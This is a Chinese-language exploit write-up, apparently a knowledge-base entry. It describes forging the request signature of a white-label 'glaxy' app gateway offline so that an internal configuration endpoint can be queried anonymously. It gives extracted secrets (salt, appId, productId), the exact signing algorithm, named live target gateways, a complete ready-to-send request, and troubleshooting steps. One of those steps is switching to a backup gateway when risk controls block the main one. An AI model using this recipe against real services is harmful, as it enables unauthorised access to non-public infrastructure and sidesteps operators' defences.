# glaxy App 网关 (_glaxy_91a2c0_) 签名离线伪造 → 匿名调 /dynamic/query 泄露热更/CDN/线路内部域名

## 原理
App 原生客户端的网关签名算法可从 APK（真机抓包对照复算）完整还原，之后可离线伪造任意请求签名。
本部署（91a2c0 命名空间）配方：
- salt = NOKINGRULESFOREVE
- qid = uuid4（nonce）
- sign = md5hex( md5hex(ASCSort(salt + qid)) + ASCSort(srcStr) )
- srcStr = body + qid + appId + v + domainName + token + parentId + deviceId
- ASCSort = 对整个字符串做字符升序排序（''.join(sorted(s))）

关键通用结论：glaxy 网关签名配方**随部署不同而不同**——
- tus5r4 命名空间（kb id 160）：E=字符降序、无 salt、需先 POST /webToken 换匿名 token 两步流；
- 91a2c0 命名空间（本条）：salt+双 md5+ASCSort 升序、token 空串直调一步通。
换目标必须从该产品自己的 APK 提取 appId/productId/salt 与算法，不能照搬其它部署的值。

## 前置条件
- App 客户端常量（均可从 APK/前端包提取，无需任何账号登录）：
  - appId = ZSv7ScnEHTWrEA5Xh3Wcw9sBdFeaC8lr
  - productId = PcTfdNK4EdJvxLpbvoV8Kn2798OrtxE2
  - salt = NOKINGRULESFOREVE
- 目标网关：https://91a2c0app.winforever.bio（含同 productId 备用网关 https://91a2c0app.greenteayaya.green，实测同配方同样打通）

## 请求（未登录 curl 即通，HTTP/2 header 全小写）
POST /_glaxy_91a2c0_/dynamic/query HTTP/2
host: 91a2c0app.winforever.bio
token: 
qid: <uuid4>
appid: ZSv7ScnEHTWrEA5Xh3Wcw9sBdFeaC8lr
v: 1.0.0
domainname: https://91a2c0app.winforever.bio
parentid: 
deviceid: f257543a49d6ca2b0381ce3ccac61ae2
sign: md5hex(md5hex(ASCSort(salt+qid)) + ASCSort(srcStr))，srcStr=body+qid+appId+v+domainName+token+parentId+deviceId
content-type: application/json; charset=utf-8

{"productId":"PcTfdNK4EdJvxLpbvoV8Kn2798OrtxE2","bizCode":"MOBILE_AGQJ_CONFIG"}

## 成功判据
HTTP/2 200 + {"head":{"errCode":"0000","errMsg":"操作成功",...},"body":{"data":[...]}}，
data 内泄露内部配置域名：
- AGQJ-HOTUPDATE-H5 / AGQJ-HOTUPDATE-H5-DOMAIN-LIST：热更域名清单（如 https://su.elio888.com;https://152.32.185.101:8888;https://down.aaz01a.com）
- CDN / CDN_LIST：前端静态资源域名（如 https://91a2c0front.studentxi.com;https://91a2c0front.jandemetal.com）

## 失败时的常见原因
- 返回 GW_899998「非法访问」：签名第二段 srcStr 没做 ASCSort（对照实验：第二段未排序时 8 发全 GW_899998，fact#5082）——先核对排序方向（升序）与拼接顺序。
- 返回 GW_880102「签名验证失败」（本族网关通用判别，见 kb id 159）：签名头被识别但值不符——检查 salt/appId/qid 是否现场重算、body 是否紧凑 JSON。
- appId/productId/salt 是随包常量，不同白标产品互不相同，必须取自当前产品 APK，别复用其它部署的值。
- 主网关被风控/不可达时，同 productId 的备用线路域名（如 91a2c0app.greenteayaya.green）通常同配方，可直接换打。

## 影响边界
限于白标 App 公共配置接口的匿名读取（热更/CDN/线路域名清单），未取得账户会话、未触及账户/业务数据接口。